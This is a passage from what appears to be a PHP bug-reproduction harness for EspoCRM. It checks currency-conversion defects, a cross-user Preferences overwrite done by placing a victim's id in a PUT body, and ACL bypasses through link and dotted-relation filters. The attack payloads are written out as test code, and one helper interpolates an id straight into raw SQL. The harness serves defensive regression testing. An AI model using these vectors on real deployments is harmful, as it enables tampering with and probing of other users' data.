                . 'without bcmath, CalculatorUtil silently falls back to float arithmetic and masks B1.',
            'actual' => sprintf(
                'Missing BCMath capability: ext-bcmath=%s, bcdiv=%s, bcmul=%s.',
                extension_loaded('bcmath') ? 'YES' : 'NO',
                /** @phpstan-ignore function.alreadyNarrowedType */
                function_exists('bcdiv') ? 'YES' : 'NO',
                /** @phpstan-ignore function.alreadyNarrowedType */
                function_exists('bcmul') ? 'YES' : 'NO',
            ),
            'evidence' => [
                'extBcmathLoaded' => extension_loaded('bcmath'),
                /** @phpstan-ignore function.alreadyNarrowedType */
                'bcdivExists' => function_exists('bcdiv'),
                /** @phpstan-ignore function.alreadyNarrowedType */
                'bcmulExists' => function_exists('bcmul'),
            ],
            'sourceFile' => $sourceFile,
        ];
    }

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var EventDispatcher $eventDispatcher */
    $eventDispatcher = $setupApp->getContainer()->get('eventDispatcher');

    $restoreConfig = reproSetTempConfig($setupApp, [
        'currencyList' => ['USD', 'EUR', 'VND'],
        'defaultCurrency' => 'USD',
        'baseCurrency' => 'USD',
    ]);

    /** @var list<string> $createdCurrencyRecordIds */
    $createdCurrencyRecordIds = [];
    /** @var array<string, string> $restoredCurrencyRecordStatuses */
    $restoredCurrencyRecordStatuses = [];
    /** @var list<string> $createdCurrencyRateIds */
    $createdCurrencyRateIds = [];
    /** @var list<string> $createdOpportunityIds */
    $createdOpportunityIds = [];

    try {
        // Seed real EspoCRM 10.1.4 CurrencyRecord + CurrencyRecordRate rows for EUR (1.2) and VND (0.00004).
        $todayStr = (new DateTimeImmutable('now', new DateTimeZone('UTC')))->format('Y-m-d');
        $ensureCurrencyRate = static function (string $code, string $rateStr) use (
            $em,
            $todayStr,
            &$createdCurrencyRecordIds,
            &$restoredCurrencyRecordStatuses,
            &$createdCurrencyRateIds,
        ): void {
            /** @var ?CurrencyRecord $rec */
            $rec = $em->getRDBRepositoryByClass(CurrencyRecord::class)
                ->where([CurrencyRecord::FIELD_CODE => $code])
                ->findOne();
            if ($rec === null) {
                /** @var CurrencyRecord $rec */
                $rec = $em->createEntity(CurrencyRecord::ENTITY_TYPE, [
                    CurrencyRecord::FIELD_CODE => $code,
                    CurrencyRecord::FIELD_STATUS => CurrencyRecord::STATUS_ACTIVE,
                ]);
                $createdCurrencyRecordIds[] = $rec->getId();
            } elseif ($rec->getStatus() !== CurrencyRecord::STATUS_ACTIVE) {
                $restoredCurrencyRecordStatuses[$rec->getId()] = $rec->getStatus();
                $rec->setStatus(CurrencyRecord::STATUS_ACTIVE);
                $em->saveEntity($rec);
            }

            /** @var CurrencyRecordRate $rateRow */
            $rateRow = $em->createEntity(CurrencyRecordRate::ENTITY_TYPE, [
                CurrencyRecordRate::ATTR_RECORD_ID => $rec->getId(),
                CurrencyRecordRate::FIELD_BASE_CODE => 'USD',
                CurrencyRecordRate::FIELD_DATE => $todayStr,
                CurrencyRecordRate::FIELD_RATE => $rateStr,
            ]);
            $createdCurrencyRateIds[] = $rateRow->getId();
        };
        $ensureCurrencyRate('EUR', '1.2');
        $ensureCurrencyRate('VND', '0.00004');
        $setupApp->getContainer()->getByClass(DataManager::class)->clearCache();
        $eventDispatcher->dispatch(new CurrencyRateUpdate());

        $createOpp = static function (string $label) use ($em, &$createdOpportunityIds): Entity {
            $opp = $em->createEntity(Opportunity::ENTITY_TYPE, [
                'name' => $label,
                'amount' => 100.0,
                'amountCurrency' => 'USD',
            ]);
            $createdOpportunityIds[] = $opp->getId();

            return $opp;
        };
        $oppCtrl = $createOpp('BUG43 Currency Ctrl Opp');
        $oppVnd = $createOpp('BUG43 Currency VND Opp');
        $oppNegSingle = $createOpp('BUG43 Currency NegRate Single Opp');
        $oppZeroSingle = $createOpp('BUG43 Currency ZeroRate Single Opp');
        $oppNegMass = $createOpp('BUG43 Currency NegRate Mass Opp');
        $oppZeroMass = $createOpp('BUG43 Currency ZeroRate Mass Opp');
        $oppMassConflict = $createOpp('BUG43 Currency MassConflict Opp');
        $oppMassValid = $createOpp('BUG43 Currency MassValid Opp');

        $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
        /** @var ActionService $actionService */
        $actionService = $adminApp->getInjectableFactory()->create(ActionService::class);
        /** @var MassConvertCurrency $realMassConvert */
        $realMassConvert = $adminApp->getInjectableFactory()->create(MassConvertCurrency::class);

        // B0 Positive control: USD -> EUR (rate 1.2) converts 100 USD -> ~83.33 EUR cleanly.
        $actionService->process(
            Opportunity::ENTITY_TYPE,
            'convertCurrency',
            $oppCtrl->getId(),
            (object) ['targetCurrency' => 'EUR'],
        );
        $oppCtrlAfter = $em->getEntityById(Opportunity::ENTITY_TYPE, $oppCtrl->getId());
        $ctrlEurOk = $oppCtrlAfter !== null
            && $oppCtrlAfter->get('amountCurrency') === 'EUR'
            && abs((float) $oppCtrlAfter->get('amount') - 83.33) < 0.05;

        // B1: USD -> VND (rate 0.00004, PHP float-to-string '4.0E-5') throws unhandled ValueError in bcdiv.
        $b1VndThrewValueError = false;
        $b1VndConvertedOk = false;
        try {
            $actionService->process(
                Opportunity::ENTITY_TYPE,
                'convertCurrency',
                $oppVnd->getId(),
                (object) ['targetCurrency' => 'VND'],
            );
            $oppVndAfter = $em->getEntityById(Opportunity::ENTITY_TYPE, $oppVnd->getId());
            $b1VndConvertedOk = $oppVndAfter !== null
                && $oppVndAfter->get('amountCurrency') === 'VND'
                && abs((float) $oppVndAfter->get('amount') - 2500000.0) < 1.0;
        } catch (ValueError) {
            $b1VndThrewValueError = true;
        }

        // B2: Negative (-2.0) and zero (0.0) override rates on BOTH ConvertCurrency AND real MassConvertCurrency.
        $probeBadRate = static function (callable $invoke, string $oppId) use ($em): array {
            $rejectedBadRequest = false;
            $threwMathError = false;
            try {
                $invoke();
            } catch (BadRequest) {
                $rejectedBadRequest = true;
            } catch (DivisionByZeroError|ValueError) {
                $threwMathError = true;
            }
            $reloaded = $em->getEntityById(Opportunity::ENTITY_TYPE, $oppId);
            $amt = $reloaded !== null ? (float) $reloaded->get('amount') : 0.0;
            $cur = $reloaded !== null ? (string) ($reloaded->get('amountCurrency') ?? '') : '';
            $failed = !$rejectedBadRequest
                || $threwMathError
                || abs($amt - 100.0) > 0.01
                || $cur !== 'USD';

            return [
                'rejected' => $rejectedBadRequest,
                'mathError' => $threwMathError,
                'amount' => $amt,
                'currency' => $cur,
                'failed' => $failed,
            ];
        };

        $b2aSingleNeg = $probeBadRate(
            static function () use ($actionService, $oppNegSingle): void {
                $actionService->process(
                    Opportunity::ENTITY_TYPE,
                    'convertCurrency',
                    $oppNegSingle->getId(),
                    (object) ['targetCurrency' => 'EUR', 'rates' => (object) ['EUR' => -2.0]],
                );
            },
            $oppNegSingle->getId(),
        );
        $b2bSingleZero = $probeBadRate(
            static function () use ($actionService, $oppZeroSingle): void {
                $actionService->process(
                    Opportunity::ENTITY_TYPE,
                    'convertCurrency',
                    $oppZeroSingle->getId(),
                    (object) ['targetCurrency' => 'EUR', 'rates' => (object) ['EUR' => 0.0]],
                );
            },
            $oppZeroSingle->getId(),
        );
        $b2cMassNeg = $probeBadRate(
            static function () use ($realMassConvert, $oppNegMass): void {
                $realMassConvert->process(
                    MassActionParams::createWithIds(Opportunity::ENTITY_TYPE, [$oppNegMass->getId()]),
                    MassActionData::fromRaw((object) ['targetCurrency' => 'EUR', 'rates' => (object) ['EUR' => -2.0]]),
                );
            },
            $oppNegMass->getId(),
        );
        $b2dMassZero = $probeBadRate(
            static function () use ($realMassConvert, $oppZeroMass): void {
                $realMassConvert->process(
                    MassActionParams::createWithIds(Opportunity::ENTITY_TYPE, [$oppZeroMass->getId()]),
                    MassActionData::fromRaw((object) ['targetCurrency' => 'EUR', 'rates' => (object) ['EUR' => 0.0]]),
                );
            },
            $oppZeroMass->getId(),
        );
        $b2AnyFailed = $b2aSingleNeg['failed']
            || $b2bSingleZero['failed']
            || $b2cMassNeg['failed']
            || $b2dMassZero['failed'];

        // B3: SQL-order-independent 2-record batch wrapping the REAL EntityConverterFactory in a delegating decorator:
        //   - Injects Conflict on whichever record MassConvertCurrency visits FIRST (immune to random hex ID sort
        //     order under MariaDB's unordered `WHERE id IN (?, ?)` primary-key scan).
        //   - Delegates the 2nd visited record to the real DefaultEntityConverter -> MUST convert to ~83.33 EUR
        //     (proving `continue;`, NOT `break;`, 100% of the time with a real MassConvertCurrency positive control).
        /** @var EntityConverterFactory $realConverterFactory */
        $realConverterFactory = $adminApp->getInjectableFactory()->create(EntityConverterFactory::class);
        $batchOppIds = [$oppMassConflict->getId(), $oppMassValid->getId()];
        $conflictOppId = '';
        /** @var list<string> $visitedOppIds */
        $visitedOppIds = [];
        $claimFirstForConflict = static function (string $eid) use (&$conflictOppId, &$visitedOppIds): bool {
            $visitedOppIds[] = $eid;

            if ($conflictOppId === '') {
                $conflictOppId = $eid;

                return true;
            }

            return false;
        };

        $decoratingFactory = new class ($realConverterFactory, $claimFirstForConflict) extends EntityConverterFactory {
            /**
             * @param \Closure(string): bool $claimFirstForConflict
             */
            public function __construct(
                private EntityConverterFactory $innerFactory,
                private \Closure $claimFirstForConflict,
            ) {
            }

            public function create(string $entityType): EntityConverter
            {
                $innerConverter = $this->innerFactory->create($entityType);

                return new class ($innerConverter, $this->claimFirstForConflict) implements EntityConverter {
                    /**
                     * @param EntityConverter<Entity> $inner
                     * @param \Closure(string): bool $claimFirstForConflict
                     */
                    public function __construct(
                        private EntityConverter $inner,
                        private \Closure $claimFirstForConflict,
                    ) {
                    }

                    public function convert(Entity $entity, string $targetCurrency, CurrencyRates $rates): void
                    {
                        if (($this->claimFirstForConflict)($entity->getId())) {
                            $entity->set('amount', 777.0);
                            $entity->set('amountCurrency', $targetCurrency);

                            throw new Conflict('BUG43 simulated conversion conflict on first visited record.');
                        }

                        $this->inner->convert($entity, $targetCurrency, $rates);
                    }
                };
            }
        };

        /** @var MassConvertCurrency $massConvert */
        $massConvert = $adminApp->getInjectableFactory()->createWith(MassConvertCurrency::class, [
            'converterFactory' => $decoratingFactory,
        ]);
        $massRes = $massConvert->process(
            MassActionParams::createWithIds(Opportunity::ENTITY_TYPE, $batchOppIds),
            MassActionData::fromRaw((object) ['targetCurrency' => 'EUR']),
        );
        $massResultIds = $massRes->getIds();

        $validOppId = $conflictOppId === $batchOppIds[0] ? $batchOppIds[1] : $batchOppIds[0];
        $b3DecoratorInvoked = $conflictOppId !== '' && in_array($conflictOppId, $batchOppIds, true);

        $oppMassConflictAfter = $conflictOppId !== '' ? $em->getEntityById(Opportunity::ENTITY_TYPE, $conflictOppId) : null;
        $oppMassConflictAmt = $oppMassConflictAfter !== null ? (float) $oppMassConflictAfter->get('amount') : 0.0;
        $oppMassConflictCur = $oppMassConflictAfter !== null
            ? (string) ($oppMassConflictAfter->get('amountCurrency') ?? '')
            : '';

        $oppMassValidAfter = $em->getEntityById(Opportunity::ENTITY_TYPE, $validOppId);
        $oppMassValidAmt = $oppMassValidAfter !== null ? (float) $oppMassValidAfter->get('amount') : 0.0;
        $oppMassValidCur = $oppMassValidAfter !== null
            ? (string) ($oppMassValidAfter->get('amountCurrency') ?? '')
            : '';

        $b3ValidConvertedOk = $oppMassValidCur === 'EUR'
            && abs($oppMassValidAmt - 83.33) < 0.05
            && in_array($validOppId, $massResultIds, true);
        $b3ConflictSavedCorrupted = in_array($conflictOppId, $massResultIds, true)
            || abs($oppMassConflictAmt - 100.0) > 0.01
            || $oppMassConflictCur !== 'USD'
            || $massRes->getCount() !== 1;
        $b3Failed = $b3ConflictSavedCorrupted || !$b3ValidConvertedOk;
    } finally {
        reproRunCleanupSteps(
            $restoreConfig,
            static function () use ($em, $createdOpportunityIds): void {
                foreach ($createdOpportunityIds as $oppId) {
                    $loadedOpp = $em->getEntityById(Opportunity::ENTITY_TYPE, $oppId);
                    if ($loadedOpp !== null) {
                        $em->removeEntity($loadedOpp);
                    }
                }
            },
            static function () use ($em, $createdCurrencyRateIds): void {
                foreach ($createdCurrencyRateIds as $rateId) {
                    $loadedRate = $em->getEntityById(CurrencyRecordRate::ENTITY_TYPE, $rateId);
                    if ($loadedRate !== null) {
                        $em->removeEntity($loadedRate);
                    }
                }
            },
            static function () use ($em, $createdCurrencyRecordIds): void {
                foreach ($createdCurrencyRecordIds as $recId) {
                    $loadedRec = $em->getEntityById(CurrencyRecord::ENTITY_TYPE, $recId);
                    if ($loadedRec !== null) {
                        $em->removeEntity($loadedRec);
                    }
                }
            },
            static function () use ($em, $restoredCurrencyRecordStatuses): void {
                foreach ($restoredCurrencyRecordStatuses as $recId => $origStatus) {
                    $loadedRec = $em->getEntityById(CurrencyRecord::ENTITY_TYPE, $recId);
                    if ($loadedRec instanceof CurrencyRecord) {
                        $loadedRec->setStatus($origStatus);
                        $em->saveEntity($loadedRec);
                    }
                }
            },
            static function () use ($setupApp): void {
                $setupApp->getContainer()->getByClass(DataManager::class)->clearCache();
            },
            static function () use ($eventDispatcher): void {
                $eventDispatcher->dispatch(new CurrencyRateUpdate());
            },
        );
    }

    if (!$ctrlEurOk || !$b3DecoratorInvoked) {
        $status = 'ERROR';
    } elseif (
        $b1VndThrewValueError
        || !$b1VndConvertedOk
        || $b2AnyFailed
        || $b3Failed
    ) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_43_ID,
        'status' => $status,
        'expected' => 'USD->EUR conversion succeeds (positive control); USD->VND (rate 0.00004) converts cleanly '
            . 'without ValueError; negative (-2.0) and zero (0.0) currency rates throw BadRequest on BOTH '
            . 'ConvertCurrency and MassConvertCurrency without mutating DB; MassConvertCurrency skips the '
            . 'conflicting record (continue;, not break;) while converting the subsequent valid record (count=1).',
        'actual' => sprintf(
            'ctrlEur=%s; B1_VND[valueError=%s,convertedOk=%s]; '
            . 'B2[sNeg=%s(%.2f %s), sZero=%s(mathErr=%s), mNeg=%s(%.2f %s), mZero=%s(mathErr=%s)]; '
            . 'B3_Mass[count=%d, conflictAmt=%.2f %s, validOk=%s(%.2f %s)].',
            $ctrlEurOk ? 'YES' : 'NO',
            $b1VndThrewValueError ? 'YES' : 'NO',
            $b1VndConvertedOk ? 'YES' : 'NO',
            $b2aSingleNeg['failed'] ? 'FAIL' : 'OK',
            $b2aSingleNeg['amount'],
            $b2aSingleNeg['currency'],
            $b2bSingleZero['failed'] ? 'FAIL' : 'OK',
            $b2bSingleZero['mathError'] ? 'YES' : 'NO',
            $b2cMassNeg['failed'] ? 'FAIL' : 'OK',
            $b2cMassNeg['amount'],
            $b2cMassNeg['currency'],
            $b2dMassZero['failed'] ? 'FAIL' : 'OK',
            $b2dMassZero['mathError'] ? 'YES' : 'NO',
            $massRes->getCount(),
            $oppMassConflictAmt,
            $oppMassConflictCur,
            $b3ValidConvertedOk ? 'YES' : 'NO',
            $oppMassValidAmt,
            $oppMassValidCur,
        ),
        'evidence' => [
            'ctrlEurOk' => $ctrlEurOk,
            'b1VndThrewValueError' => $b1VndThrewValueError,
            'b1VndConvertedOk' => $b1VndConvertedOk,
            'b2aSingleNeg' => $b2aSingleNeg,
            'b2bSingleZero' => $b2bSingleZero,
            'b2cMassNeg' => $b2cMassNeg,
            'b2dMassZero' => $b2dMassZero,
            'b2AnyFailed' => $b2AnyFailed,
            'massConvertCount' => $massRes->getCount(),
            'massResultIds' => $massResultIds,
            'oppMassConflictAmt' => $oppMassConflictAmt,
            'oppMassConflictCur' => $oppMassConflictCur,
            'oppMassValidAmt' => $oppMassValidAmt,
            'oppMassValidCur' => $oppMassValidCur,
            'b3ValidConvertedOk' => $b3ValidConvertedOk,
            'b3DecoratorInvoked' => $b3DecoratorInvoked,
            'b3ConflictOppId' => $conflictOppId,
            'b3ValidOppId' => $validOppId,
            'b3VisitedIds' => $visitedOppIds,
            'b3ConflictSavedCorrupted' => $b3ConflictSavedCorrupted,
            'b3Failed' => $b3Failed,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-44:
 *   `PreferencesService::update()` authorizes against the route `$userId` (`processAccessCheck($userId)`)
 *   and loads `Preferences` for `$userId`, then blindly calls `$entity->set($data)` without stripping
 *   or rejecting a mismatched `$data->id`. Because `Repositories\Preferences::save()` persists using
 *   `$entity->getId()`, a regular user can pass `id => $victimId` in the JSON body to overwrite another
 *   user's `preferences` row and `autofollow` rows in MariaDB.
 *
 * @return array<string, mixed>
 */
function runBug44PreferencesBodyIdCrossUserOverwrite(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_44_ID];
    $password = 'Bug44Pass123!';
    $attackerUserName = 'repro_bug44_attacker';
    $victimUserName = 'repro_bug44_victim';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    /**
     * @return ?array<string, mixed>
     */
    $readRawPrefsData = static function (string $userId) use ($em): ?array {
        $raw = $em->getSqlExecutor()
            ->execute("SELECT data FROM preferences WHERE id = '{$userId}'")
            ->fetchColumn();

        if (!is_string($raw) || $raw === '') {
            return null;
        }

        $decoded = json_decode($raw, true);

        if (!is_array($decoded)) {
            return null;
        }

        /** @var array<string, mixed> $decoded */
        return $decoded;
    };

    $countAccountAutofollow = static function (string $userId) use ($em): int {
        return $em->getRDBRepository(Autofollow::ENTITY_TYPE)
            ->where([
                'userId' => $userId,
                'entityType' => Account::ENTITY_TYPE,
            ])
            ->count();
    };

    $attackerId = null;
    $victimId = null;

    try {
        $attacker = reproCreateRegularUserWithRole($setupApp, $attackerUserName, $password, []);
        $victim = reproCreateRegularUserWithRole($setupApp, $victimUserName, $password, []);
        $attackerId = $attacker->getId();
        $victimId = $victim->getId();

        // Seed victim's baseline Preferences and confirm initial MariaDB state.
        /** @var ?Preferences $victimPrefsSeed */
        $victimPrefsSeed = $em->getEntityById(Preferences::ENTITY_TYPE, $victimId);
        if (!$victimPrefsSeed instanceof Preferences) {
            throw new RuntimeException('BUG-44 setup failed: could not load victim Preferences.');
        }

        $victimPrefsSeed->set([
            'language' => 'en_US',
            'signature' => 'victim-original-sig',
            'autoFollowEntityTypeList' => [],
        ]);
        $em->saveEntity($victimPrefsSeed);

        $victimInitialData = $readRawPrefsData($victimId);
        $victimInitialAutoFollow = $countAccountAutofollow($victimId);
        $setupOk = is_array($victimInitialData)
            && ($victimInitialData['language'] ?? null) === 'en_US'
            && ($victimInitialData['signature'] ?? null) === 'victim-original-sig'
            && $victimInitialAutoFollow === 0;

        $attackerApp = reproBootAuthenticatedApp($applicationParams, $attackerUserName, $password);

        /**
         * Invoke the real HTTP PUT /api/v1/Preferences/{id} controller path
         * (Controllers\Preferences::putActionUpdate -> PreferencesService::update).
         *
         * @param array<string, mixed> $bodyPayload
         */
        $invokePutPreferences = static function (
            Application $app,
            string $routeUserId,
            array $bodyPayload,
        ): stdClass {
            $psrReq = (new ServerRequestFactory())
                ->createServerRequest('PUT', '/api/v1/Preferences/' . $routeUserId)
                ->withHeader('Content-Type', 'application/json');
            $psrReq->getBody()->write(json_encode($bodyPayload, JSON_THROW_ON_ERROR));
            $psrReq->getBody()->rewind();
            $req = new RequestWrapper($psrReq, '', ['id' => $routeUserId]);

            /** @var PreferencesController $controller */
            $controller = $app->getInjectableFactory()->create(PreferencesController::class);

            return $controller->putActionUpdate($req);
        };

        // Positive controls: attacker updates their OWN Preferences cleanly via PUT /Preferences/{attackerId}
        // both without 'id' and WITH matching body 'id' === $attackerId (preventing over-broad fixes that
        // blindly reject every payload carrying an 'id' key from falsely reporting FIXED).
        $posCtrlThrew = false;
        $posCtrlError = null;
        $posCtrlSameIdOk = false;
        try {
            $invokePutPreferences($attackerApp, $attackerId, [
                'signature' => 'attacker-own-sig',
            ]);
            $sameIdMap = $invokePutPreferences($attackerApp, $attackerId, [
                'id' => $attackerId,
                'signature' => 'attacker-own-sig-with-id',
            ]);
            $posCtrlSameIdOk = ($sameIdMap->id ?? null) === $attackerId;
        } catch (Throwable $e) {
            $posCtrlThrew = true;
            $posCtrlError = get_class($e) . ': ' . $e->getMessage();
        }

        $attackerDataAfterCtrl = $readRawPrefsData($attackerId);
        $victimDataAfterCtrl = $readRawPrefsData($victimId);
        $posCtrlOk = $setupOk
            && !$posCtrlThrew
            && $posCtrlSameIdOk
            && is_array($attackerDataAfterCtrl)
            && ($attackerDataAfterCtrl['signature'] ?? null) === 'attacker-own-sig-with-id'
            && is_array($victimDataAfterCtrl)
            && ($victimDataAfterCtrl['language'] ?? null) === 'en_US'
            && ($victimDataAfterCtrl['signature'] ?? null) === 'victim-original-sig';

        // Defect vector: attacker sends PUT /Preferences/{attackerId} with victim's ID inside JSON body payload.
        $attackRejected = false;
        $attackExceptionClass = null;
        $returnedIdAfterAttack = null;
        try {
            $updatedValueMap = $invokePutPreferences($attackerApp, $attackerId, [
                'id' => $victimId,
                'language' => 'de_DE',
                'signature' => 'overwritten-by-attacker',
                'autoFollowEntityTypeList' => [Account::ENTITY_TYPE],
            ]);
            $returnedIdAfterAttack = is_string($updatedValueMap->id ?? null)
                ? $updatedValueMap->id
                : null;
        } catch (Forbidden|BadRequest $e) {
            $attackRejected = true;
            $attackExceptionClass = $e::class;
        }

        $victimDataAfterAttack = $readRawPrefsData($victimId);
        $victimLangAfter = is_array($victimDataAfterAttack) && is_string($victimDataAfterAttack['language'] ?? null)
            ? $victimDataAfterAttack['language']
            : null;
        $victimSigAfter = is_array($victimDataAfterAttack) && is_string($victimDataAfterAttack['signature'] ?? null)
            ? $victimDataAfterAttack['signature']
            : null;
        $victimAutoFollowAfter = $countAccountAutofollow($victimId);

        $victimOverwritten = $victimSigAfter === 'overwritten-by-attacker'
            || $victimLangAfter === 'de_DE'
            || $victimAutoFollowAfter > 0;
        $victimIntact = $victimLangAfter === 'en_US'
            && $victimSigAfter === 'victim-original-sig'
            && $victimAutoFollowAfter === 0;
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $attackerId, $victimId): void {
                foreach ([$attackerId, $victimId] as $uid) {
                    if ($uid === null) {
                        continue;
                    }
                    $deleteAf = $em->getQueryBuilder()
                        ->delete()
                        ->from(Autofollow::ENTITY_TYPE)
                        ->where(['userId' => $uid])
                        ->build();
                    $em->getQueryExecutor()->execute($deleteAf);

                    $deletePrefs = $em->getQueryBuilder()
                        ->delete()
                        ->from(Preferences::ENTITY_TYPE)
                        ->where(['id' => $uid])
                        ->build();
                    $em->getQueryExecutor()->execute($deletePrefs);
                }
            },
            static function () use ($em, $attackerId, $victimId): void {
                foreach ([$attackerId, $victimId] as $uid) {
                    if ($uid === null) {
                        continue;
                    }
                    $u = $em->getEntityById(User::ENTITY_TYPE, $uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
            static function () use ($em, $attackerUserName, $victimUserName): void {
                foreach ([$attackerUserName . '_role', $victimUserName . '_role'] as $roleName) {
                    $role = $em->getRDBRepositoryByClass(Role::class)
                        ->where(['name' => $roleName])
                        ->findOne();
                    if ($role !== null) {
                        $em->removeEntity($role);
                    }
                }
            },
        );
    }

    $returnedWrongId = !$attackRejected && $returnedIdAfterAttack !== $attackerId;

    if (!$posCtrlOk) {
        $status = 'ERROR';
    } elseif ($victimOverwritten || !$victimIntact || $returnedWrongId) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_44_ID,
        'status' => $status,
        'expected' => 'Attacker updates own Preferences cleanly via PUT /api/v1/Preferences/{attackerId} (positive control); '
            . 'cross-user body id in Controllers\Preferences::putActionUpdate() -> PreferencesService::update() either '
            . 'rejects with Forbidden/BadRequest or strips body id so returned value map stays pinned to attackerId '
            . 'and victim Preferences (language=en_US, signature=victim-original-sig) and autofollow (0 Account rows) '
            . 'remain completely intact.',
        'actual' => sprintf(
            'posCtrlOk=%s%s; attackRejected=%s%s; returnedIdMatchesAttacker=%s; victimAfter[lang=%s, sig=%s, accountAutofollow=%d].',
            $posCtrlOk ? 'YES' : 'NO',
            $posCtrlError !== null ? " ({$posCtrlError})" : '',
            $attackRejected ? 'YES' : 'NO',
            $attackExceptionClass !== null ? " ({$attackExceptionClass})" : '',
            $attackRejected ? 'N/A' : ($returnedIdAfterAttack === $attackerId ? 'YES' : 'NO'),
            $victimLangAfter ?? 'null',
            $victimSigAfter ?? 'null',
            $victimAutoFollowAfter,
        ),
        'evidence' => [
            'setupOk' => $setupOk,
            'posCtrlOk' => $posCtrlOk,
            'posCtrlError' => $posCtrlError,
            'attackRejected' => $attackRejected,
            'attackExceptionClass' => $attackExceptionClass,
            'returnedIdAfterAttack' => $returnedIdAfterAttack,
            'victimLangAfter' => $victimLangAfter,
            'victimSigAfter' => $victimSigAfter,
            'victimAutoFollowAfter' => $victimAutoFollowAfter,
            'victimOverwritten' => $victimOverwritten,
            'victimIntact' => $victimIntact,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-45:
 *   Link and dotted-relation `where` filters in `Core\Select\Where` bypass target-scope read ACL,
 *   foreign record-level access control, and forbidden link-field ACL:
 *   - Vector A1: `Checker::checkLink()` calls `$acl->checkScope($foreignEntityType)` without
 *     `Table::ACTION_READ` (`Checker.php:333`), then early-returns for non-ID link operators
 *     (`isLinked`, `isNotLinked`) and `linkedWith` with `value => null` (`Checker.php:343-349`),
 *     allowing a user with `Account create=yes, read=no` via real `Contact Record\Service::find()`
 *     to probe which Contacts are linked to hidden Accounts (membership existence oracle).
 *   - Vector B0: Real `Contact Record\Service::find()` under `Account read=own` with `isLinked` (B0a)
 *     and `isNotLinked` (B0b) on `accounts` leaks/excludes `$contactOnSecret` (linked only to an
 *     unreadable admin Account), exposing foreign link membership on real `GET /Contact`.
 *   - Vector A2 (programmatic `SelectBuilder`): `Checker::checkAttributePermissionWithLink()` calls
 *     `$acl->checkScope($foreignEntityType)` without `Table::ACTION_READ`, allowing a user with
 *     `Account create=yes, read=no` to filter `Contact` by `account.description = 'SECRET-MARKER-45'`.
 *   - Vector B1 (programmatic `SelectBuilder`): `Scanner::applyLeftJoinsFromAttribute()` joins the
 *     foreign table without enforcing record-level ACL (`read=own`), allowing a user with `Account read=own`
 *     to filter `Contact` by `account.name = 'Secret Acct 45'` as an oracle against unreadable Accounts.
 *   - Vector B2 (programmatic `SelectBuilder`): `Checker::checkAttributePermissionWithLink()` omits
 *     `getScopeForbiddenFieldList($entityType)`, allowing a user with `Contact.account field read=no`
 *     (`Account read=all`) to filter by `account.name`.
 *   - Vector B3 (guard, programmatic `SelectBuilder`): Isolated field-level check (`Account.description read=no`)
 *     against User B's OWN readable Account (`OWN-MARKER-45`) so field ACL is never confounded with `read=own`.
 *
 * @return array<string, mixed>
 */
function runBug45WhereDottedRelationAclAndFieldBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_45_ID];
    $password = 'Bug45Pass123!';
    $userAName = 'repro_bug45_user_a';
    $userBName = 'repro_bug45_user_b';
    $userCName = 'repro_bug45_user_c';
    $userDName = 'repro_bug45_user_d';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $adminEntity = $em->getRDBRepositoryByClass(User::class)
        ->where([User::FIELD_USER_NAME => $adminUser])
        ->findOne();
    if ($adminEntity === null) {
        throw new RuntimeException("BUG-45 setup failed: admin user '{$adminUser}' not found.");
    }
    $adminId = $adminEntity->getId();

    $userAId = null;
    $userBId = null;
    $userCId = null;
    $userDId = null;
    $secretAccountId = null;
    $ownAccountId = null;
    $contactOnSecretId = null;
    $contactOnOwnId = null;
    $contactUnlinkedId = null;

    try {
        $userA = reproCreateRegularUserWithRole($setupApp, $userAName, $password, [
            Contact::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
            Account::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ]);
        $userAId = $userA->getId();

        $userB = reproCreateRegularUserWithRole(
            $setupApp,
            $userBName,
            $password,
            [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Account::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_OWN,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Account::ENTITY_TYPE => (object) [
                        'description' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                ],
            ],
        );
        $userBId = $userB->getId();

        $userC = reproCreateRegularUserWithRole(
            $setupApp,
            $userCName,
            $password,
            [
                Contact::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
                Account::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_NO,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_NO,
